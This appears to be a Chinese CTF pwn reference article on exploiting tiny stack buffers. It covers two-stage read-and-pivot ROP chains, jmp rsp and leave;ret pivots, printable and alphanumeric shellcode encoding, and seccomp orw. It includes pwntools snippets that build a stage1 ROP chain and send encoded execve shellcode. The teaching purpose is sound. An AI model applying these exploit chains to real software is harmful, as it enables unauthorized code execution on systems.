---
title: "CTF Pwn - CTF 极小缓冲与可打印栈迁移"
categories: ["pwn"]
topics:
  - "32 字节以内的字节预算"
  - "两阶段读入与栈迁移"
  - "可打印与无 null 编码"
  - "迁移原语与 gadget 选择"
  - "seccomp 下的 orw 收敛"
signals:
  - "read/recv 的长度参数 ≤32，且只给一次输入机会"
  - "输入被 isprint/isalnum 过滤，或禁用 0x00、0x0a、0x20"
  - "题目显式给出 jmp rsp、call rsp 或 leave; ret 之类迁移 gadget"
  - "栈缓冲只有十几到三十几字节，装不下完整 shellcode"
  - "二进制非 PIE，.bss 地址固定且可写"
  - "seccomp 只放开 read/write/open/openat，没有 execve"
  - "附件里出现 sub/and 立即数解码循环，或编码后的 ASCII 串"
load_when: "目标只允许极短输入、需要可打印或 null-free 编码，或必须在栈上完成两阶段迁移时加载本文"
---

# CTF Pwn - CTF 极小缓冲与可打印栈迁移

> **适用版本**：Linux x86-64（glibc 2.31–2.41、内核 5.15–6.12）、i386 兼容场景、Ubuntu 22.04/24.04 与 Debian 12 默认工具链
> **最后更新**：2026-12-14
> **覆盖**：<32 字节输入的预算分配、两阶段读入、可打印/null-free 解码、栈迁移原语与 seccomp 收敛
> **参考**：pwntools encoders、Linux `execve(2)`、CWE-121
> **边界**：常规 ROP 链构造见 `pwn-stack-rop.md`，字符集受限的完整编码体系见 `pwn-shellcode-printable-ascii.md`，本文只解决"缓冲极小且只能一次输入"这一约束组合

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

极小缓冲题的第一句话永远是：**这 N 个字节里，有几个是"必须"的**。把预算算错，后面所有构造都是空转。

| 看到什么 | 意味着什么 | 下一步 |
| --- | --- | --- |
| `read(0, buf, 0x10)` 且循环只跑一次 | 只有 16 字节可用，装不下任何完整 shellcode | 只能做"迁移"或"调用已有函数"，别想自解码 |
| 过滤函数是 `isprint(c)` | 只能送 0x20–0x7e，实参地址里的 0x00 会先被打回 | 先确认目标地址的高位字节是否本身可打印 |
| 过滤 `c != 0x00 && c != 0x0a` | null-free 但任意字节可用 | 优先用"部分覆盖返回地址"省字节 |
| 题目送了 `jmp rsp`（或 `call rsp`）的 gadget 地址 | 出题人明示：跳到自己刚写入的栈上 | 直接把解码后的短 payload 接在返回地址后 |
| 有 `mprotect@plt` 且参数可控 | 可以先把栈改成可执行，再 `jmp rsp` | 预算够就 ret2mprotect，不够就借已有调用 |
| seccomp 只放开 `open/openat/read/write` | 不能 `execve`，shellcode 必须 orw | 用 orw 的极简版本，长度会比 execve 多 10–20 字节 |
| 二进制非 PIE、`.bss` 地址固定 | 有一个"绝对地址已知的可写大缓冲区" | 两阶段的标准落点：先读进 .bss，再 pivot |
| 只泄露了栈地址（`printf("%p")`） | 栈上可写但地址在运行时才知道 | 把 stage2 放栈上，用泄露值算偏移 |
| `readelf -n` 出现 `x86 feature: IBT, SHSTK` | 间接跳转与 `ret` 受硬件校验 | `jmp rsp` 仍可用，但 `ret` 到非 `endbr64` 目标会崩 |
| 输入先经过 base64/hex 解码 | 有效载荷 = 输入长度 × 0.75 或 × 0.5 | 预算按解码后算，别按线上字节算 |

两条补充判据：其一，若 `read` 的第三个参数是一个变量而非常量，实际可写长度可能远大于表面值，先动态确认；其二，若栈上有 canary 且只给一次输入，基本可以断定出题人想让你走"泄露 + 覆盖"以外的路（比如格式化字符串直接写），不要硬碰 canary。

## 核心知识点

### 字节预算：23 到 32 字节能做什么

先摆事实：x86-64 上 `execve("/bin/sh", 0, 0)` 的经典实现约 23–27 字节，已经接近"极小缓冲"的上限；`orw` 版本的 `open/read/write` 通常要 40 字节以上。所以当缓冲区 ≤32 字节时，**只有三条路**：

1. **迁移**：用极少的字节把执行流搬到一个更大的缓冲区（`.bss`、栈上已知偏移、或已泄露的堆）。
2. **调用已有能力**：借程序自身的 `read`/`system`/`execve` 调用点，只改参数。
3. **部分覆盖**：只改返回地址的低 1–2 字节，落到同页内的另一个函数。

预算表（经验值，需按目标实测）：

| 目标 | 典型字节数 | 备注 |
| --- | --- | --- |
| 单条 `ret` + 一个 gadget 地址 | 8–16 | 非 PIE 时地址 6 字节可压到 6 |
| `pop rdi; ret` + 参数 + 函数地址 | 24 | 三段式最小调用 |
| 两阶段 stage1（read 到 .bss + pivot） | 24–32 | 需要 `pop rdi/rsi/rdx` 与 `syscall` 或 PLT |
| `jmp rsp` 短跳 | 2 | 若题目已给 gadget 地址，占 8 字节槽位 |
| 可打印解码器头部 | 12–20 | 解码器本身也要占预算 |

### 两阶段：先读入，再迁移

标准形态是 `read(0, target, size)` + `pivot`。stage1 的职责只有两个：**把 stage2 放到一个地址已知且足够大的地方**，**把 rsp 指过去**。

三个落点各有取舍：

- `.bss`：地址固定（非 PIE）、容量大，但需要知道确切可写段边界，且某些题会 `mprotect` 掉。
- 栈上高地址：地址需泄露，但不需要额外 `read`（stage2 可以就在同一次输入的后半段）。
- 堆：地址需泄露，且受分配器影响，最不稳定。

在"只给一次输入"的题里，第二种最常见：一次 `read` 把 stage1 + stage2 一起读进来，stage1 负责 `jmp rsp` 到 stage2 起始处。

### 可打印解码器的约束与构造

可打印约束（0x20–0x7e）下，任意 4 字节可以被编码成"一个立即数 + 一条解码指令"。常见骨架：

- `sub eax, imm32`：把 4 字节目标值写成 `imm32 - 目标值`，解码后逐段拼回栈上。
- `and eax, imm32`：只能在目标字节的高位为 0 时使用，适用面窄。
- `xor` 链：用可打印的 key 逐字节异或，代码更短但需要多一层循环。

工程要点：**解码器自身也必须可打印**。这意味着不能出现 `0x00`（`mov` 立即数常用）、不能出现 `0x0a`/`0x0d`（换行会被行缓冲截断）、不能出现 `0x20`（空格可能被参数解析吃掉）。pwntools 的 `pwnlib.encoders.encoder.encode()` 支持 `avoid=` 与 `pcre=` 约束，可以直接把这三类字节设成禁用集合。

### 无 null 的迁移原语

地址里有 `0x00` 是极小缓冲题的常态（非 PIE 的 `.text` 常是 `0x401xxx`，高位补零）。三种应对：

1. **部分覆盖**：只写返回地址的低 2 字节，保持高位不变。省字节且天然无 null。
2. **寄存器间接跳转**：`jmp rsp`、`jmp rax`、`call rsp` 都是 2 字节指令，不含 null，前提是寄存器里的值正确。
3. **栈迁移指令**：`leave; ret`（`mov rsp, rbp; pop rbp; ret`）可以把 rsp 拉回到攻击者控制的 rbp；`xchg rsp, rax` 需要先 `pop rax`。

选择顺序：**先看有没有直接可用的 `jmp rsp`，再看 `leave; ret` 能否把 rsp 拉到已控制区域，最后才考虑 `pop rsp` 类 gadget**（后者往往带 null 或需要额外 pop）。

### 时效性：当前版本窗口与失效分层

| 机制或结论 | 引入与生效窗口 | 当前状态 | 被谁取代或备注 |
| --- | --- | --- | --- |
| 栈可执行（`-z execstack`） | 老题常见 | 已封堵：现代发行版默认 NX，CTF 里仅作提示 | 由 ROP/两阶段取代 |
| `jmp rsp` 直跳 | 一直可用 | 条件可用：需 NX 关闭或先 `mprotect` | 未取代，仍是极小缓冲首选 |
| CET IBT/SHSTK | 硬件 11 代酷睿起，工具链需 `-fcf-protection` | 条件可用：二进制无 `GNU_PROPERTY` 属性即不生效 | 部分取代 ret2xxx，需改用 JOP |
| glibc `__malloc_hook` 类钩子 | 长期存在 | 已封堵：glibc 2.34 移除 malloc hooks | 由 FSOP/`_IO_str_overflow` 等取代 |
| 静态链接 + 无 libc 泄露 | 一直常见 | 可用，题目难度上升 | 无取代 |
| seccomp 白名单 orw | 一直可用 | 可用，CTF 主流 | 无取代 |
| 可打印 ASCII 编码 | 一直可用 | 可用，但解码器预算在 32 字节内很紧 | 由更短的自修改码部分取代 |

判定口径：2025–2026 的比赛里，**NX + 非 PIE + 静态链接** 是最常见的组合，`jmp rsp` 仍能命中，但一旦二进制带 CET 属性，`ret` 类迁移会被硬件拦，必须确认属性后再选原语。

### 三种典型题面

- **一次输入型**：`read(0, buf, 0x18)`，无二次机会。做法是把 stage1 与 stage2 拼在同一次输入里，靠 `jmp rsp` 直接落到后半段。
- **过滤型**：只允许 `[0-9a-zA-Z]`。做法是 alphanumeric 编码，解码器用 `sub eax, imm32` 链，或者直接用 pwntools 的 `alphanumeric()`。
- **seccomp 型**：`execve` 被禁但 `openat/read/write` 放开。做法是 orw，通常需要 40+ 字节，因此必须两阶段，stage1 只负责读入。

## 攻击链与解题流程

### Step 1：量出真实字节预算

**目的**：把"表面长度"换算成"去掉约束后的可用字节数"，避免按错误预算设计。

**命令**：

```bash
checksec --file=./chall
readelf -n ./chall | grep -A1 'GNU_PROPERTY'      # CET IBT/SHSTK
objdump -d -M intel ./chall | grep -A6 '<vuln>:'  # 看 read 的第三参数
python3 -c "print(hex(0x4011a0 & 0xffff))"        # 部分覆盖只需低 2 字节
```

**失败分支**：`objdump` 里 `read` 的长度参数来自变量 → 改用 gdb 断在 `read` 调用点，看 `rdx` 实际值；`checksec` 显示 PIE 打开 → 放弃绝对地址，转泄露或部分覆盖。

### Step 2：选定迁移入口

**目的**：在"直跳 / pivot / 已有调用点"三者中挑一个不超预算的。

**命令**：

```bash
ROPgadget --binary ./chall --only 'jmp|call|leave|pop|ret' | grep -E 'jmp rsp|call rsp|leave ; ret'
ropper --file ./chall --search 'jmp rsp'
```

**失败分支**：搜不到 `jmp rsp` 且没有 `leave; ret` → 退而求其次，找 `pop rsp` 或 `xchg rax, rsp`；若全无，说明题目期望的是"改参数调已有函数"而不是迁移，回到 Step 1 重新看 `read` 之后的代码路径。

### Step 3：构造 stage1

**目的**：用最少字节完成"读入 stage2 + 转移控制流"。

**命令**：

```python
from pwn import *
context.arch = "amd64"
# 非 PIE：read@plt + pop rdi/rsi/rdx + 已知可写 .bss
stage1  = p64(pop_rdi) + p64(0)            # stdin
stage1 += p64(pop_rsi) + p64(BSS)          # 落点
stage1 += p64(pop_rdx) + p64(0x400)        # 长度
stage1 += p64(read_plt)
stage1 += p64(jmp_rsp)                      # 或 leave; ret
assert len(stage1) <= 0x30, len(stage1)
```

**失败分支**：`len(stage1)` 超出预算 → 换"读进栈上已有缓冲区"的短路径（省掉 `pop rsi`），或找 `pop rsi; pop r15; ret` 之外的紧凑 gadget 链；若目标是 32 位，寄存器名与调用约定要整体改写。

### Step 4：编码 stage2 并拼接

**目的**：让 stage2 通过字符集过滤，同时保证解码器本身也在预算内。

**命令**：

```python
from pwn import *
from pwnlib.encoders import encoder
raw = asm(shellcraft.amd64.linux.sh())
enc = encoder.alphanumeric(raw)          # 只含 [0-9A-Za-z]，必然通过 isalnum 过滤
print(f"raw={len(raw)} enc={len(enc)}")
assert len(stage1) + len(enc) <= budget   # 预算不足时先压缩明文，再做编码
io.send(stage1 + enc)
```

**失败分支**：编码器报错 → 说明约束过紧（例如只允许 8 个字符），改用 `encode()` 自定义 avoid 集合或先换更短的原始载荷；解码后长度暴涨 → 用 `sub eax, imm32` 链替代逐字节异或，通常能压掉三成。

### Step 5：验证与稳定性

**目的**：确认"一次输入即可打通"，且不依赖竞态。

**命令**：

```bash
gdb -q ./chall -ex 'b *0x4011a0' -ex 'r < payload.bin' -ex 'x/8i $pc' -ex 'info registers rsp rbp'
for i in $(seq 1 5); do python3 exp.py | tail -1; done
```

**失败分支**：本地通远程崩 → 地址或偏移被环境变量长度影响（栈上 stage2 位置漂移），改用 `.bss` 落点；`jmp rsp` 落在 stage2 中间 → 检查栈上是否还有对齐填充或 `ret` 之后的 8 字节返回值。

## 常见变体与绕过

1. **纯栈两阶段**：stage1 与 stage2 同包发送，`jmp rsp` 直接落到后半段。失效条件：栈不可执行且无 `mprotect`。
2. **`.bss` 落点**：先用 `read` 写 `.bss`，再 `leave; ret` 迁移。失效条件：PIE 打开且泄露不足。
3. **部分覆盖返回地址**：只改低 2 字节跳到同页函数。失效条件：目标函数不在同一 64 KB 段。
4. **可打印 sub-encoding**：`sub eax, imm32` 链，每 4 字节一段。失效条件：目标字节含 `0x00` 且必须在栈上对齐。
5. **alphanumeric 编码**：`[0-9A-Za-z]` 约束，靠自修改码。失效条件：输入长度上限过小，编码后翻倍。
6. **UTF-16 宽字符过滤**：每字节后跟 `0x00`，实际可用字节减半。失效条件：过滤把 `0x00` 也去掉。
7. **hex 字符集**：只允许 `[0-9a-f]`，需要 nibble 级编码。失效条件：解码器本身要吃 20+ 字节。
8. **大小写不敏感过滤**：只能用小写（或大写）一种。失效条件：可用字符集小于 26 个。
9. **orw 收敛**：`execve` 被禁，改用 `openat/read/write`。失效条件：`openat` 也被禁，需要 `open` 或 `sendfile`。
10. **ret2mprotect**：先改栈权限再跳。失效条件：`mprotect` 参数不可控或预算不足。
11. **一次性输入的格式化字符串**：不走栈溢出，直接写返回地址。失效条件：格式化字符串被过滤。
12. **CET 下的 JOP 替代**：`ret` 被 SHSTK 拦，改用 `jmp`/`call` 组合。失效条件：目标 gadget 不以 `endbr64` 开头。

## 工具与脚本模板

1. `checksec --file=./chall`：NX/PIE/Canary/RELRO 一次看全。
2. `readelf -n ./chall`：读 `GNU_PROPERTY` 判断 CET 是否生效。
3. `ROPgadget --only 'jmp|call|leave|pop|ret'`：迁移 gadget 的主要来源。
4. `ropper --search 'jmp rsp'`：备选搜索，语义更宽松。
5. `one_gadget ./libc.so.6`：预算够时的"一条地址换 shell"。
6. `pwntools` 的 `asm`/`shellcraft`：生成最小原语并量长度。
7. `pwnlib.encoders.encoder.encode`（avoid/expr/pcre 参数）与 `alphanumeric()`：按字符集约束编码。
8. `seccomp-tools dump ./chall`：确认 orw 白名单。
9. `gdb` + `pwndbg`：`telescope $rsp` 看栈布局，`vmmap` 看权限。
10. `nasm -f bin -o out.bin src.asm`：手写短指令时快速迭代。
11. `objdump -d -M intel`：确认 gadget 前后指令边界，避免落到指令中间。
12. `xxd -g1 payload.bin`：核对最终字节里有没有被过滤的字符。

```python
#!/usr/bin/env python3
# tiny_budget.py — 只读预算检查：统计载荷长度、被禁字节、并按字符集估算编码后体积
# 用法: python3 tiny_budget.py payload.bin [--limit 32] [--charset printable|alnum|hex]
import argparse
import sys

CHARSET = {
    "printable": set(range(0x20, 0x7F)),
    "alnum": set(b"0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"),
    "hex": set(b"0123456789abcdef"),
}
# 常见被过滤的"隐形杀手"：NUL 截断、换行打断 read、空格被参数解析吃掉
AVOID = {0x00: "NUL（字符串截断）", 0x0A: "LF（行缓冲截断）",
         0x0D: "CR（行缓冲截断）", 0x20: "空格（参数解析）"}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("path")
    ap.add_argument("--limit", type=int, default=32, help="缓冲区字节上限")
    ap.add_argument("--charset", choices=sorted(CHARSET), default="printable")
    a = ap.parse_args()

    blob = open(a.path, "rb").read()
    print(f"[*] 载荷 {len(blob)} 字节，预算 {a.limit} 字节，剩余 {a.limit - len(blob)}")

    bad = [(i, b) for i, b in enumerate(blob) if b in AVOID]
    for i, b in bad[:8]:
        print(f"[!] 偏移 {i:#04x}: 0x{b:02x} {AVOID[b]}")
    print(f"[*] 命中隐形杀手字节 {len(bad)} 处")

    cs = CHARSET[a.charset]
    outside = [i for i, b in enumerate(blob) if b not in cs]
    print(f"[*] 字符集 {a.charset} 之外有 {len(outside)} 字节" +
          ("" if not outside else f"，首个位于偏移 {outside[0]:#x}"))

    # 粗略体积估算：sub 链每 4 字节目标约需 6–8 字节编码，alnum 约 2 倍
    factor = {"printable": 1.8, "alnum": 2.2, "hex": 2.0}[a.charset]
    est = int(len(blob) * factor)
    print(f"[*] 按 {a.charset} 编码后约 {est} 字节" +
          ("（已超预算，需缩短明文载荷）" if est > a.limit else "（在预算内）"))
    if est > a.limit:
        sys.exit(1)


if __name__ == "__main__":
    main()
```

## 易错点与验证

| 错误现象 | 根因 | 验证方法 |
| --- | --- | --- |
| `read` 返回 0，程序直接退出 | 发送时用了 `sendline`，`\n` 被算进长度或被过滤 | 改 `send`，并在 gdb 里看 `read` 返回值 |
| `jmp rsp` 落地后崩溃在无效指令 | 栈上偏移算错，落在 stage1 自己的字节里 | `telescope $rsp` 对齐，确认 stage2 起始偏移 |
| 解码器把自身也解掉 | 解码循环的结束条件用长度而非地址 | 用 `cmp`/`jnz` 明确边界，或把解码器放在栈上更低地址 |
| 本地通，远程崩 | 环境变量长度改变栈地址，stage2 位置漂移 | 改用 `.bss` 固定落点，或泄露后动态算 |
| 含 `0x00` 的地址写不进去 | `read` 遇到 NUL 不截断，但过滤函数会 | 先确认过滤是"检查"还是"遇到即停" |
| CET 开启后 `ret` 到 gadget 直接结束 | SHSTK 校验返回地址不在影子栈上 | `readelf -n` 看属性，改用 `jmp`/`call` 迁移 |
| 编码后长度翻倍超预算 | 逐字节异或编码开销大 | 换 `sub eax, imm32` 链，或先用 `shellcraft` 压缩明文 |

## 进阶方向

- **更短的自修改码**：利用栈上已有字节做"就地解码"，把解码器压到 8 字节以内。
- **JOP/COP 迁移**：CET 普及后，`ret` 链会逐步让位给 `jmp [reg]` 分发器，值得单独建模。
- **编码器自动搜索**：把"字符集 + 长度 + 禁用字节"作为约束交给 z3，比手写编码器稳定。
- **orw 的极简化**：`openat` + `sendfile` 可把长度压到 30 字节级，见 `pwn-shellcode-syscall-only.md`。
- **字符集专题**：可打印、alphanumeric、大小写不敏感、宽字符各有专门手法，见 `pwn-shellcode-printable-ascii.md`。
- **常规 ROP 基础**：本文假设你已会构造链，若不然先读 `pwn-stack-rop.md`。

## 参考来源

- pwntools 官方文档 `pwnlib.encoders`：`encode(avoid=..., pcre=...)` 的约束接口，<https://docs.pwntools.com/en/stable/encoders.html>（访问于 2026-12-14）
- pwntools 仓库（`shellcraft`/`asm`/`ROP` 上游），<https://github.com/Gallopsled/pwntools>（访问于 2026-12-14）
- Linux `execve(2)` 手册页：系统调用号与参数语义，<https://man7.org/linux/man-pages/man2/execve.2.html>（访问于 2026-12-14）
- Linux `mprotect(2)` 手册页：把栈改成可执行时的权限语义，<https://man7.org/linux/man-pages/man2/mprotect.2.html>（访问于 2026-12-14）
- GNU C Library 手册（字符串/内存函数行为与错误处理），<https://www.gnu.org/software/libc/manual/html_node/index.html>（访问于 2026-12-14）
- libc-database：按符号偏移反查 libc 版本，<https://github.com/niklasb/libc-database>（访问于 2026-12-14）
- CWE-121 Stack-based Buffer Overflow，<https://cwe.mitre.org/data/definitions/121.html>（访问于 2026-12-14）
- CWE-787 Out-of-bounds Write，<https://cwe.mitre.org/data/definitions/787.html>（访问于 2026-12-14）
